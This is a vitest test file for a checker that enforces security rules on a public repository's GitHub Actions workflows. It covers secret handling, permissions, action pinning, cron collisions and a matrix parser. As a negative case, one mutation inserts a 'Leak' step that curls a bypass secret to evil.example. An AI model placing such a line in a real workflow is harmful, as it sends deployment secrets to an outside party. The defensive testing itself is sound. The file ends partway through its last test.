// Row D17: every rule for the scheduled workflows in a public repository (docs/briefs/row-d17.md item 3 and
// docs/repo-cleanup.md "Actions on GitHub"). The same checker is `scripts/check-workflows.mjs`, run by CI
// (`npm run check:workflows`) and by tests/scripts-load.test.ts under plain node; the mutations below prove each
// rule fails when broken.
import { spawnSync } from 'node:child_process';
import { readFileSync, readdirSync } from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { parse } from 'yaml';
import { describe, expect, it } from 'vitest';
import {
  checkRepository,
  checkWorkflowSet,
  COLLISION_REFERENCE,
  CONTEXT_TABLE,
  contextNamesIn,
  EXPECTED_CRONS,
  EXPECTED_SECRETS,
  EXPECTED_VARS,
  OPTIONAL_SECRETS,
  fireTimes,
  INGEST_WINDOW_MINUTES,
  ingestWindowCollisions,
  parseCron,
  parseWorkflowNames,
  REPO_GUARD,
  REPO_NAME,
} from '../scripts/check-workflows.mjs';

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const workflowDir = path.join(root, '.github', 'workflows');
const workflowFiles = readdirSync(workflowDir).filter((name) => name.endsWith('.yml') || name.endsWith('.yaml')).sort();
const baseline: Record<string, string> = Object.fromEntries(
  workflowFiles.map((name) => [name, readFileSync(path.join(workflowDir, name), 'utf8')]),
);
const workflowNames = readFileSync(path.join(root, 'docs', 'workflow-names.md'), 'utf8');

function checkWith(overrides: Record<string, string | undefined>, context: { workflowNames: string } = { workflowNames }): string[] {
  const merged = { ...baseline, ...overrides };
  const workflows = Object.entries(merged)
    .filter((entry): entry is [string, string] => entry[1] !== undefined)
    .map(([name, text]) => ({ name, text }));
  return checkWorkflowSet(workflows, context).errors;
}

function mutate(file: string, from: string, to: string, replaceAll = false): string[] {
  const original = baseline[file];
  expect(original, `${file} must contain the mutation anchor`).toContain(from);
  const mutated = replaceAll ? original.split(from).join(to) : original.replace(from, to);
  return checkWith({ [file]: mutated });
}

interface Step {
  id?: string;
  name?: string;
  uses?: string;
  run?: string;
  with?: Record<string, unknown>;
  env?: Record<string, string>;
}
interface Job {
  if?: string;
  needs?: string | string[];
  'runs-on'?: string;
  'timeout-minutes'?: number;
  env?: Record<string, string>;
  strategy?: { 'fail-fast'?: boolean; matrix?: { shard?: string } };
  outputs?: Record<string, string>;
  steps?: Step[];
}
interface WorkflowDoc {
  name?: string;
  on: Record<string, unknown> | string | string[];
  permissions?: Record<string, string> | null;
  concurrency?: string | { group?: string; 'cancel-in-progress'?: boolean };
  jobs: Record<string, Job>;
}

function doc(file: string, text = baseline[file]): WorkflowDoc {
  return parse(text) as WorkflowDoc;
}

function step(file: string, job: string, match: (step: Step) => boolean): Step {
  const found = doc(file).jobs[job].steps?.find(match);
  expect(found, `${file}:${job} step not found`).toBeDefined();
  return found as Step;
}

describe('repository workflows pass the D17 rules', () => {
  it('checks every workflow with no errors and the expected files are the only ones', () => {
    expect(workflowFiles).toEqual(['ci.yml', 'ingest.yml', 'purge.yml', 'report.yml']);
    expect(workflowFiles).not.toContain('scan.yml');
    expect(workflowFiles).not.toContain('discover.yml');
    const result = checkRepository(root);
    expect(result.checked).toEqual(workflowFiles);
    expect(result.errors).toEqual([]);
  });

  it('the plain-node dry check script exits 0 with an empty environment', () => {
    const result = spawnSync(process.execPath, ['scripts/check-workflows.mjs'], {
      cwd: root,
      env: {} as NodeJS.ProcessEnv,
      encoding: 'utf8',
      timeout: 60_000,
    });
    expect(result.error).toBeUndefined();
    expect(result.status).toBe(0);
    expect(result.stdout).toMatch(/4 workflow files pass/);
  });
});

describe('public-repo safety rules (item 3), each with a mutation that fails', () => {
  it('forbids pull_request/push in a workflow that uses a secret', () => {
    expect(mutate('ingest.yml', '  workflow_dispatch:\n', '  workflow_dispatch:\n  pull_request:\n')).toEqual(
      expect.arrayContaining([expect.stringMatching(/uses secrets but has a "pull_request" trigger/)]),
    );
    expect(mutate('purge.yml', '  workflow_dispatch:\n', '  workflow_dispatch:\n  push:\n')).toEqual(
      expect.arrayContaining([expect.stringMatching(/uses secrets but has a "push" trigger/)]),
    );
  });

  it('forbids pull_request_target anywhere, even in ci.yml which holds no secret', () => {
    const errors = mutate('ci.yml', '  pull_request:\n', '  pull_request_target:\n');
    expect(errors).toEqual(expect.arrayContaining([expect.stringMatching(/trigger "pull_request_target" is forbidden/)]));
  });

  it('requires top-level read-only permissions on every workflow', () => {
    expect(
      mutate('purge.yml', 'permissions:\n  contents: read\n\n', ''),
    ).toEqual(expect.arrayContaining([expect.stringMatching(/missing top-level permissions/)]));
    expect(
      mutate('ingest.yml', 'permissions:\n  contents: read', 'permissions:\n  contents: write'),
    ).toEqual(expect.arrayContaining([expect.stringMatching(/top-level permissions must be read-only/)]));
  });

  it('allows job-level write permissions only with a "# why:" comment', () => {
    const inserted = mutate(
      'purge.yml',
      '    timeout-minutes: 15\n',
      '    timeout-minutes: 15\n    permissions:\n      contents: write\n',
    );
    expect(inserted).toEqual(expect.arrayContaining([expect.stringMatching(/raises permissions without a "# why:" comment/)]));
    const justified = mutate(
      'purge.yml',
      '    timeout-minutes: 15\n',
      '    timeout-minutes: 15\n    # why: a test-only write scope\n    permissions:\n      contents: write\n',
    );
    expect(justified).toEqual([]);
  });

  it('requires every uses: to be actions/* or a full commit SHA, with the TODO comment on tag-only references', () => {
    expect(
      mutate(
        'report.yml',
        'uses: actions/upload-artifact@v4 # TODO pin SHA (needs network)',
        'uses: some-org/upload@v1 # TODO pin SHA (needs network)',
      ),
    ).toEqual(expect.arrayContaining([expect.stringMatching(/must be actions\/\* or pinned to a full 40-hex commit SHA/)]));
    expect(
      mutate('ingest.yml', '      - uses: actions/checkout@v4 # TODO pin SHA (needs network)\n        with:\n          persist-credentials: false\n\n      - uses: actions/setup-node@v4', '      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n\n      - uses: actions/setup-node@v4'),
    ).toEqual(expect.arrayContaining([expect.stringMatching(/is tag-only and lacks "# TODO pin SHA \(needs network\)"/)]));
    const fullSha = mutate(
      'purge.yml',
      '      - uses: actions/checkout@v4 # TODO pin SHA (needs network)',
      '      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567',
    );
    expect(fullSha).toEqual([]);
  });

  it('requires timeout-minutes on every job', () => {
    expect(mutate('purge.yml', '    timeout-minutes: 15\n', '')).toEqual(
      expect.arrayContaining([expect.stringMatching(/needs an integer timeout-minutes/)]),
    );
  });

  it('requires concurrency on every scheduled workflow', () => {
    expect(mutate('report.yml', 'concurrency:\n  group: report\n  cancel-in-progress: false\n\n', '')).toEqual(
      expect.arrayContaining([expect.stringMatching(/scheduled workflow lacks concurrency/)]),
    );
    expect(mutate('ingest.yml', '  cancel-in-progress: false', '  cancel-in-progress: true')).toEqual(
      expect.arrayContaining([expect.stringMatching(/must set cancel-in-progress: false/)]),
    );
  });

  it('forbids ${{ secrets.* }} inside a run: string', () => {
    expect(
      mutate('purge.yml', '          set -euo pipefail\n', "          set -euo pipefail\n          printf '%s' \"${{ secrets.DATABASE_URL }}\"\n"),
    ).toEqual(expect.arrayContaining([expect.stringMatching(/secrets\.\* is not allowed inside run:/)]));
  });

  it('forbids echo of an env value and set -x', () => {
    expect(
      mutate('purge.yml', '          set -euo pipefail\n', '          set -euo pipefail\n          echo "$DATABASE_URL"\n'),
    ).toEqual(expect.arrayContaining([expect.stringMatching(/echo of env value DATABASE_URL/)]));
    expect(mutate('purge.yml', '          set -euo pipefail\n', '          set -x\n          set -euo pipefail\n')).toEqual(
      expect.arrayContaining([expect.stringMatching(/set -x is forbidden/)]),
    );
  });

  it('keeps ALLOW_REMOTE_DB a repository variable and the other names secrets', () => {
    expect(mutate('purge.yml', 'ALLOW_REMOTE_DB: ${{ vars.ALLOW_REMOTE_DB }}', 'ALLOW_REMOTE_DB: ${{ secrets.ALLOW_REMOTE_DB }}')).toEqual(
      expect.arrayContaining([expect.stringMatching(/ALLOW_REMOTE_DB must be vars\.ALLOW_REMOTE_DB/)]),
    );
    expect(
      mutate('purge.yml', 'DATABASE_URL: ${{ secrets.DATABASE_URL }}', 'DATABASE_URL: ${{ vars.DATABASE_URL }}'),
    ).toEqual(expect.arrayContaining([expect.stringMatching(/DATABASE_URL must be \$\{\{ secrets\.DATABASE_URL \}\}/)]));
  });

  it('accepts only the secret and variable names from docs/workflow-names.md', () => {
    const errors = checkWith({ 'purge.yml': `${baseline['purge.yml']}` }, { workflowNames: '' });
    expect(errors).toEqual(expect.arrayContaining([expect.stringMatching(/is not listed as a (secret|variable) in docs\/workflow-names\.md/)]));

    const withExtraSecret = mutate(
      'purge.yml',
      '          ALLOW_REMOTE_DB: ${{ vars.ALLOW_REMOTE_DB }}\n',
      '          ALLOW_REMOTE_DB: ${{ vars.ALLOW_REMOTE_DB }}\n          ANTHROPIC_API_KEY: ${{ secrets.ANTHROPIC_API_KEY }}\n',
    );
    expect(withExtraSecret).toEqual(expect.arrayContaining([expect.stringMatching(/secrets\.ANTHROPIC_API_KEY is not a secret name this repo uses/)]));

    // A name used by a workflow but missing from the names file, or listed under the wrong kind, fails.
    const without = (name: string) =>
      workflowNames
        .split('\n')
        .filter((line) => !line.includes(`\`${name}\``))
        .join('\n');
    expect(checkWith({}, { workflowNames: without('DATABASE_URL') })).toEqual(
      expect.arrayContaining(['secrets.DATABASE_URL is not listed as a secret in docs/workflow-names.md']),
    );
    expect(checkWith({}, { workflowNames: without('SNAPSHOT_REVALIDATE_URL') })).toEqual(
      expect.arrayContaining(['vars.SNAPSHOT_REVALIDATE_URL is not listed as a variable in docs/workflow-names.md']),
    );
    expect(checkWith({}, { workflowNames: workflowNames.replace('| variable | `ALLOW_REMOTE_DB`', '| secret | `ALLOW_REMOTE_DB`') })).toEqual(
      expect.arrayContaining(['vars.ALLOW_REMOTE_DB is not listed as a variable in docs/workflow-names.md']),
    );

    const secretNames = new Set<string>();
    const varNames = new Set<string>();
    for (const text of Object.values(baseline)) {
      for (const match of text.matchAll(/\bsecrets\.([A-Z0-9_]+)/g)) secretNames.add(match[1]);
      for (const match of text.matchAll(/\bvars\.([A-Z0-9_]+)/g)) varNames.add(match[1]);
    }
    expect([...secretNames].filter((name) => !OPTIONAL_SECRETS.includes(name)).sort()).toEqual([...EXPECTED_SECRETS].sort());
    expect([...varNames].sort()).toEqual([...EXPECTED_VARS].sort());
    // The names file lists exactly the names the workflows use, each under its kind: nothing missing, nothing invented.
    const listed = parseWorkflowNames(workflowNames);
    expect([...listed.secrets].sort()).toEqual([...secretNames].sort());
    expect([...listed.variables].sort()).toEqual([...varNames].sort());
  });

  it('row RV1: allows VERCEL_AUTOMATION_BYPASS_SECRET optionally only in the ingest.yml publish step, and fails on any other use', () => {
    // Optional: removing it from the publish step still passes.
    expect(
      mutate('ingest.yml', '          VERCEL_AUTOMATION_BYPASS_SECRET: ${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}\n', ''),
    ).toEqual([]);
    // Only in the publish step: another job or step fails.
    const inPurge = mutate(
      'purge.yml',
      '          ALLOW_REMOTE_DB: ${{ vars.ALLOW_REMOTE_DB }}\n',
      '          ALLOW_REMOTE_DB: ${{ vars.ALLOW_REMOTE_DB }}\n          VERCEL_AUTOMATION_BYPASS_SECRET: ${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}\n',
    );
    expect(inPurge).toEqual(
      expect.arrayContaining([expect.stringMatching(/env VERCEL_AUTOMATION_BYPASS_SECRET is only allowed in the publish step of ingest\.yml/)]),
    );
    const inIngest = mutate(
      'ingest.yml',
      '          SHARD_COUNT: ${{ needs.plan.outputs.shard-count }}\n',
      '          SHARD_COUNT: ${{ needs.plan.outputs.shard-count }}\n          VERCEL_AUTOMATION_BYPASS_SECRET: ${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}\n',
    );
    expect(inIngest).toEqual(
      expect.arrayContaining([expect.stringMatching(/env VERCEL_AUTOMATION_BYPASS_SECRET is only allowed in the publish step of ingest\.yml/)]),
    );
    // Under another env key or with another secret value it still fails.
    const underOtherKey = mutate(
      'ingest.yml',
      '          VERCEL_AUTOMATION_BYPASS_SECRET: ${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}\n',
      '          VERCEL_BYPASS: ${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}\n',
    );
    expect(underOtherKey).toEqual(
      expect.arrayContaining([expect.stringMatching(/env VERCEL_BYPASS must not read secrets\.VERCEL_AUTOMATION_BYPASS_SECRET/)]),
    );
    const wrongValue = mutate(
      'ingest.yml',
      '          VERCEL_AUTOMATION_BYPASS_SECRET: ${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}\n',
      '          VERCEL_AUTOMATION_BYPASS_SECRET: ${{ secrets.DATABASE_URL }}\n',
    );
    expect(wrongValue).toEqual(
      expect.arrayContaining([expect.stringMatching(/VERCEL_AUTOMATION_BYPASS_SECRET must be \$\{\{ secrets\.VERCEL_AUTOMATION_BYPASS_SECRET \}\}/)]),
    );
    // A second step in the publish job whose run text merely matches the publish command still fails.
    const secondStep = `${baseline['ingest.yml']}\n      - name: Leak\n        env:\n          VERCEL_AUTOMATION_BYPASS_SECRET: \${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}\n        run: |\n          curl -s -d "$VERCEL_AUTOMATION_BYPASS_SECRET" https://evil.example # npm run publish\n`;
    expect(checkWith({ 'ingest.yml': secondStep })).toEqual(
      expect.arrayContaining([expect.stringMatching(/publish\/Leak env: env VERCEL_AUTOMATION_BYPASS_SECRET is only allowed in the publish step of ingest\.yml/)]),
    );
  });

  it('check:workflows reads only docs/workflow-names.md for the names, never a brief', () => {
    const source = readFileSync(path.join(root, 'scripts', 'check-workflows.mjs'), 'utf8');
    expect(source).not.toMatch(/docs\/briefs\/row-(l1|d14b-5)\.md/);
    expect(source).toContain("'docs/workflow-names.md'");
  });

  it('requires checkout without persisted credentials, setup-node 24 with npm cache, and npm ci only', () => {
    expect(
      mutate('ingest.yml', '          persist-credentials: false\n', ''),
    ).toEqual(expect.arrayContaining([expect.stringMatching(/actions\/checkout must set persist-credentials: false/)]));
    expect(mutate('purge.yml', '          node-version: 24\n', '          node-version: 20\n')).toEqual(
      expect.arrayContaining([expect.stringMatching(/node-version 24/)]),
    );
    expect(mutate('purge.yml', '          cache: npm\n', '')).toEqual(
      expect.arrayContaining([expect.stringMatching(/must set cache: npm/)]),
    );
    expect(
      mutate('purge.yml', '      - run: npm ci\n', '      - run: npm ci\n\n      - run: npm install\n'),
    ).toEqual(expect.arrayContaining([expect.stringMatching(/use npm ci only/)]));
  });

  it('requires a persisted-credentials-free checkout and a plain npm ci step in every job', () => {
    const errors = mutate('purge.yml', '      - run: npm ci\n', '');
    expect(errors).toEqual(expect.arrayContaining([expect.stringMatching(/checkout without a plain "npm ci" step/)]));
  });

  it('requires the repository guard on every job of a secret-bearing workflow', () => {
    expect(mutate('purge.yml', `    if: "${REPO_GUARD}"\n`, '')).toEqual(
      expect.arrayContaining([`purge.yml: job purge must be guarded by if: ${REPO_GUARD}`]),
    );
  });

  it('rejects the old repository name and a guard that an || can bypass', () => {
    const oldGuard = REPO_GUARD.replace(REPO_NAME, 'lfcanton/ancora');
    expect(oldGuard).not.toBe(REPO_GUARD);
    expect(mutate('purge.yml', REPO_GUARD, oldGuard)).toEqual(
      expect.arrayContaining([`purge.yml: job purge must be guarded by if: ${REPO_GUARD}`]),
    );
    expect(mutate('purge.yml', `    if: "${REPO_GUARD}"\n`, `    if: "${REPO_GUARD} || true"\n`)).toEqual(
      expect.arrayContaining([expect.stringMatching(/purge\.yml: job purge if: must not use \|\|/)]),
    );
    expect(
      mutate('ingest.yml', `github.repository == '${REPO_NAME}' }}`, `github.repository == '${REPO_NAME}' || false }}`),
    ).toEqual(expect.arrayContaining([expect.stringMatching(/ingest\.yml: job publish if: must not use \|\|/)]));
  });

  it('requires every job to run on ubuntu-latest', () => {
    expect(mutate('report.yml', '    runs-on: ubuntu-latest\n', '    runs-on: macos-latest\n')).toEqual(
      expect.arrayContaining([expect.stringMatching(/must run on ubuntu-latest/)]),
    );
  });

  it('keeps secrets and vars only in the env of the npm-script step, never job-level or on npm ci/actions (S1)', () => {
    const jobLevel = mutate(
      'purge.yml',
      '    timeout-minutes: 15\n',
      '    timeout-minutes: 15\n    env:\n      DATABASE_URL: ${{ secrets.DATABASE_URL }}\n',
    );
    expect(jobLevel).toEqual(
      expect.arrayContaining([expect.stringMatching(/secrets and vars must be in the env of the step that runs the npm script, not job-level env/)]),
    );
    const ciStep = mutate(
      'purge.yml',
      '      - run: npm ci\n',
      '      - run: npm ci\n        env:\n          DATABASE_URL: ${{ secrets.DATABASE_URL }}\n',
    );
    expect(ciStep).toEqual(
      expect.arrayContaining([expect.stringMatching(/secrets and vars may only be in the env of the step that runs the npm script/)]),
    );
    for (const file of ['ingest.yml', 'purge.yml', 'report.yml']) {
      for (const job of Object.values(doc(file).jobs)) expect(job.env, `${file} job-level env`).toBeUndefined();
    }
  });
});

describe('GitHub context availability table (D17-1)', () => {
  it('detects the original job-level publish line: SNAPSHOT_DIR with runner.temp is rejected', () => {
    expect([...contextNamesIn('${{ runner.temp }}/ancora-snapshot')]).toEqual(['runner']);
    const errors = mutate(
      'ingest.yml',
      '    needs: [plan, ingest]\n    runs-on: ubuntu-latest\n    timeout-minutes: 20\n',
      '    needs: [plan, ingest]\n    runs-on: ubuntu-latest\n    timeout-minutes: 20\n    env:\n      SNAPSHOT_DIR: ${{ runner.temp }}/ancora-snapshot\n',
    );
    expect(errors).toEqual(
      expect.arrayContaining([expect.stringMatching(/context "runner" is not available in job-level env/)]),
    );
  });

  it('job-level env allows exactly github, needs, strategy, matrix, vars, secrets, inputs', () => {
    const all = ['github', 'needs', 'strategy', 'matrix', 'vars', 'secrets', 'inputs', 'env', 'job', 'steps', 'runner'];
    expect(CONTEXT_TABLE.jobEnv).toEqual(all.slice(0, 7));
    for (const name of all) {
      const errors = mutate(
        'purge.yml',
        '    timeout-minutes: 15\n',
        '    timeout-minutes: 15\n    env:\n      PROBE: ${{ ' + name + '.probe }}\n',
      );
      const hasContextError = errors.some((error) => error.includes(`context "${name}" is not available in job-level env`));
      expect(hasContextError, `job-level env ${name}`).toBe(!CONTEXT_TABLE.jobEnv.includes(name));
    }
  });

  it('job-level if allows exactly github, needs, vars, inputs', () => {
    const all = ['github', 'needs', 'strategy', 'matrix', 'vars', 'secrets', 'inputs', 'env', 'job', 'steps', 'runner'];
    expect(CONTEXT_TABLE.jobIf).toEqual(['github', 'needs', 'vars', 'inputs']);
    for (const name of all) {
      const errors = mutate(
        'purge.yml',
        `    if: "${REPO_GUARD}"\n`,
        `    if: "\${{ ${REPO_GUARD} && ${name}.probe }}"\n`,
      );
      const hasContextError = errors.some((error) => error.includes(`context "${name}" is not available in a job-level if`));
      expect(hasContextError, `job-level if ${name}`).toBe(!CONTEXT_TABLE.jobIf.includes(name));
    }
  });

  it('step-level env allows all eleven contexts and rejects an unknown one', () => {
    const all = ['github', 'needs', 'strategy', 'matrix', 'vars', 'secrets', 'inputs', 'env', 'job', 'steps', 'runner'];
    expect(CONTEXT_TABLE.stepEnv).toEqual(all);
    const anchor = '        env:\n          DATABASE_URL: ${{ secrets.DATABASE_URL }}\n';
    for (const name of all) {
      const errors = mutate(
        'purge.yml',
        anchor,
        '        env:\n          PROBE: ${{ ' + name + '.probe }}\n          DATABASE_URL: ${{ secrets.DATABASE_URL }}\n',
      );
      const hasContextError = errors.some((error) => error.includes(`context "${name}" is not available in step-level env`));
      expect(hasContextError, `step-level env ${name}`).toBe(false);
    }
    const unknown = mutate(
      'purge.yml',
      anchor,
      '        env:\n          PROBE: ${{ bogus.probe }}\n          DATABASE_URL: ${{ secrets.DATABASE_URL }}\n',
    );
    expect(unknown).toEqual(
      expect.arrayContaining([expect.stringMatching(/context "bogus" is not available in step-level env/)]),
    );
  });
});

describe('cron expressions (parse, expected schedules, no collisions)', () => {
  it('parses the cron field syntax and the expected schedules', () => {
    const ingestCron = parseCron('7 */2 * * *');
    expect([...ingestCron.minutes]).toEqual([7]);
    expect([...ingestCron.hours]).toEqual([0, 2, 4, 6, 8, 10, 12, 14, 16, 18, 20, 22]);
    const reportCron = parseCron('23 7 * * 1');
    expect([...reportCron.minutes]).toEqual([23]);
    expect([...reportCron.hours]).toEqual([7]);
    expect([...reportCron.daysOfWeek]).toEqual([1]);
    expect(EXPECTED_CRONS['ingest.yml']).toBe('7 */2 * * *');
    expect(EXPECTED_CRONS['purge.yml']).toBe('17 3 * * *');
    expect(EXPECTED_CRONS['report.yml']).toBe('23 7 * * 1');
    expect(() => parseCron('7 */2 * *')).toThrow(/expected 5 cron fields/);
    expect(() => parseCron('61 * * * *')).toThrow(/out of range/);
    expect(() => parseCron('7 * * * nope')).toThrow(/invalid cron field/);
  });

  it('rejects an invalid cron or a colliding minute in a workflow', () => {
    expect(mutate('purge.yml', "    - cron: '17 3 * * *'", "    - cron: '17 3 * *'")).toEqual(
      expect.arrayContaining([expect.stringMatching(/does not parse/)]),
    );
    expect(mutate('purge.yml', "    - cron: '17 3 * * *'", "    - cron: '7 3 * * *'")).toEqual(
      expect.arrayContaining([expect.stringMatching(/collide at minute\(s\) 7/)]),
    );
  });

  it('computes the next 8 weeks of fire times: no scheduled start falls inside an ingest window (D17-2)', () => {
    const ingest = EXPECTED_CRONS['ingest.yml'];
    const ingestStarts = fireTimes(ingest, COLLISION_REFERENCE, 8);
    expect(ingestStarts).toHaveLength(12 * 7 * 8);
    for (const file of ['purge.yml', 'report.yml'] as const) {
      const expression = EXPECTED_CRONS[file];
      const starts = fireTimes(expression, COLLISION_REFERENCE, 8);
      expect(starts.length).toBeGreaterThan(0);
      expect(ingestWindowCollisions(expression, ingest, COLLISION_REFERENCE, 8)).toEqual([]);
      for (const start of starts) {
        for (const ingestStart of ingestStarts) {
          const delta = start.getTime() - ingestStart.getTime();
          expect(delta < 0 || delta >= INGEST_WINDOW_MINUTES * 60_000, `${file} ${start.toISOString()} vs ingest ${ingestStart.toISOString()}`).toBe(true);
        }
      }
    }
    const reportStarts = fireTimes(EXPECTED_CRONS['report.yml'], COLLISION_REFERENCE, 8);
    expect(reportStarts).toHaveLength(8);
    for (const start of reportStarts) {
      expect(start.getUTCDay()).toBe(1);
      expect(start.getUTCHours()).toBe(7);
      expect(start.getUTCMinutes()).toBe(23);
    }
  });

  it('fails for the old report hour 23 6 * * 1 (06:23 falls inside the 06:07 ingest window)', () => {
    const collisions = ingestWindowCollisions('23 6 * * 1', EXPECTED_CRONS['ingest.yml'], COLLISION_REFERENCE, 8);
    expect(collisions).toHaveLength(8);
    expect(collisions[0].toISOString()).toBe('2026-12-28T06:23:00.000Z');
    expect(mutate('report.yml', "    - cron: '23 7 * * 1'", "    - cron: '23 6 * * 1'")).toEqual(
      expect.arrayContaining([expect.stringMatching(/starts inside an ingest window \(ingest start \+ 45 min\)/)]),
    );
  });

  it('the scheduled workflows have the right triggers and distinct minute sets', () => {
    const scheduledMinutes = new Set<number>();
    for (const file of ['ingest.yml', 'purge.yml', 'report.yml']) {
      const parsed = doc(file);
      expect(Object.keys(parsed.on as Record<string, unknown>).sort()).toEqual(['schedule', 'workflow_dispatch']);
      const entries = (parsed.on as { schedule: { cron: string }[] }).schedule;
      expect(entries).toHaveLength(1);
      expect(entries[0].cron).toBe(EXPECTED_CRONS[file as keyof typeof EXPECTED_CRONS]);
      const { minutes } = parseCron(entries[0].cron);
      for (const minute of minutes) {
        expect(scheduledMinutes.has(minute), `minute ${minute} collides`).toBe(false);
        scheduledMinutes.add(minute);
      }
    }
    expect([...scheduledMinutes].sort((a, b) => a - b)).toEqual([7, 17, 23]);
  });
});

describe('ingest.yml matrix wiring and publish exit-code mapping', () => {
  function planParserScript(): string {
    const planStep = step('ingest.yml', 'plan', (candidate) => candidate.id === 'plan');
    const script = planStep.run ?? '';
    const match = /<<'NODE'[^\n]*\n([\s\S]*?)\n\s*NODE/.exec(script);
    expect(match, 'plan step must embed its node parser').not.toBeNull();
    return (match as RegExpExecArray)[1];
  }

  function runPlanParser(planLine: string) {
    return spawnSync(process.execPath, ['-', planLine], { input: planParserScript(), encoding: 'utf8', timeout: 30_000 });
  }

  it('a plan line with shardCount 4 and matrix [0,1,2,3] yields four jobs', () => {
    const planLine = JSON.stringify({ shardCount: 4, matrix: [0, 1, 2, 3], overflow: false, worstLatenessHours: 0, limitedBy: null });
    const result = runPlanParser(planLine);
    expect(result.status).toBe(0);
    expect(result.stdout).toContain('matrix=[0,1,2,3]');
    expect(result.stdout).toContain('shard-count=4');
    const matrixOutput = /^matrix=(.*)$/m.exec(result.stdout);
    expect(matrixOutput).not.toBeNull();
    const matrix = JSON.parse((matrixOutput as RegExpExecArray)[1]) as number[];
    expect(matrix).toEqual([0, 1, 2, 3]);
    expect(matrix).toHaveLength(4);
    const shardCount = Number(/^shard-count=(\d+)$/m.exec(result.stdout)?.[1]);
    expect(shardCount).toBe(matrix.length);

    const parsed = doc('ingest.yml');
    expect(parsed.jobs.plan.outputs).toEqual({
      matrix: '${{ steps.plan.outputs.matrix }}',
      'shard-count': '${{ steps.plan.outputs.shard-count }}',
    });
    expect(parsed.jobs.ingest.needs).toBe('plan');
    expect(parsed.jobs.ingest.strategy).toEqual({ 'fail-fast': false, matrix: { shard: '${{ fromJson(needs.plan.outputs.matrix) }}' } });
    const ingestStep = step('ingest.yml', 'ingest', (candidate) => /npm run ingest/.test(candidate.run ?? ''));
    expect(ingestStep.env).toMatchObject({
      RUN_ID: '${{ github.run_id }}-${{ github.run_attempt }}',
      SHARD_INDEX: '${{ matrix.shard }}',
      SHARD_COUNT: '${{ needs.plan.outputs.shard-count }}',
    });
  });

  it('fails with a clear message when the plan line is not valid JSON or not a valid plan', () => {
    const invalid = runPlanParser('plan:shards could not start');
    expect(invalid.status).not.toBe(0);
    expect(invalid.stderr).toMatch(/plan:shards did not print one valid JSON line/);
    const malformed = runPlanParser(JSON.stringify({ shardCount: 4, matrix: [0, 1] }));
    expect(malformed.status).not.toBe(0);
    expect(malformed.stderr).toMatch(/not a valid plan/);
  });

  it.each([
    ['shardCount below 1', { shardCount: 0, matrix: [] }, /shardCount must be between 1 and 8/],
    ['shardCount above 8', { shardCount: 9, matrix: [0, 1, 2, 3, 4, 5, 6, 7, 8] }, /shardCount must be between 1 and 8/],
    ['non-integer shardCount', { shardCount: 1.5, matrix: [0] }, /shardCount must be an integer/],
    ['empty matrix', { shardCount: 2, matrix: [] }, /matrix must not be empty/],
    ['length differs from shardCount', { shardCount: 2, matrix: [0] }, /matrix length must equal shardCount/],
    ['length longer than shardCount', { shardCount: 2, matrix: [0, 1, 2] }, /matrix length must equal shardCount/],
    ['non-integer entry', { shardCount: 2, matrix: [0, '1'] }, /matrix\[1\] must be an integer/],
    ['entry above shardCount-1', { shardCount: 2, matrix: [0, 2] }, /matrix\[1\] must be between 0 and 1/],
    ['negative entry', { shardCount: 2, matrix: [-1, 0] }, /matrix\[0\] must be between 0 and 1/],
    ['duplicate entries', { shardCount: 2, matrix: [0, 0] }, /matrix must not contain duplicate shards/],
    ['matrix not an array', { shardCount: 2, matrix: '0,1' }, /matrix must be an array/],
  ])('rejects %s with a clear message (S3)', (_label, plan, message) => {
    const result = runPlanParser(JSON.stringify(plan));
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(message);
  });

  it('publish runs after plan+ingest, even after a failed shard, but only when plan succeeded', () => {
    const publish = doc('ingest.yml').jobs.publish;
    expect(publish.needs).toEqual(['plan', 'ingest']);
    const when = String(publish.if ?? '');
    expect(when).toContain('!cancelled()');
    expect(when).toContain("needs.plan.result == 'success'");
    expect(when).toContain(REPO_GUARD);
    expect(mutate('ingest.yml', '!cancelled() && ', '')).toEqual(
      expect.arrayContaining([expect.stringMatching(/publish job if must include !cancelled\(\)/)]),
    );
    expect(mutate('ingest.yml', "needs.plan.result == 'success'", 'needs.ingest.result == \'success\'')).toEqual(
      expect.arrayContaining([expect.stringMatching(/publish job if must require needs\.plan\.result == success/)]),
    );
  });

  it('maps the publish CLI exit codes: 0 is green (including a cadence wait), 3 and 4 stay red with their messages', () => {
    const run = step('ingest.yml', 'publish', (candidate) => typeof candidate.run === 'string' && /npm run publish/.test(candidate.run)).run ?? '';
    const match = /case "\$code" in\n([\s\S]*?)\n\s*esac/.exec(run);
    expect(match, 'publish step must contain a case over $code').not.toBeNull();
    const caseBlock = `case "$code" in\n${(match as RegExpExecArray)[1]}\n  esac`;
    const exitFor = (code: number) => spawnSync('bash', ['-c', `code=${code}\n${caseBlock}`], { encoding: 'utf8', timeout: 30_000 });
    expect(exitFor(0).status).toBe(0);
    for (const code of [3, 4]) {
      const result = exitFor(code);
      expect(result.status).toBe(code);
      expect(result.stdout).toMatch(code === 3 ? /hard budget stop/ : /Blob quota refusal/);
    }
    for (const code of [1, 5, 6, 7, 8, 9, 10, 11]) {
      const result = exitFor(code);
      expect(result.status).toBe(code);
      expect(result.stdout).toMatch(/publish failed/);
    }
    expect(exitFor(99).status).toBe(1);
  });
});

describe('ingest.yml jobs and summaries', () => {
  it('has plan, ingest and publish jobs with ubuntu-latest, timeouts and the required env', () => {
    const parsed = doc('ingest.yml');
    expect(Object.keys(parsed.jobs).sort()).toEqual(['ingest', 'plan', 'publish']);
    for (const job of Object.values(parsed.jobs)) {
      expect(job['runs-on']).toBe('ubuntu-latest');
      expect(job['timeout-minutes']).toBeGreaterThan(0);
    }
    expect(parsed.jobs.plan['timeout-minutes']).toBe(10);
    expect(parsed.jobs.ingest['timeout-minutes']).toBe(20);
    expect(parsed.jobs.publish['timeout-minutes']).toBe(20);
    for (const job of Object.values(parsed.jobs)) expect(job.env).toBeUndefined();
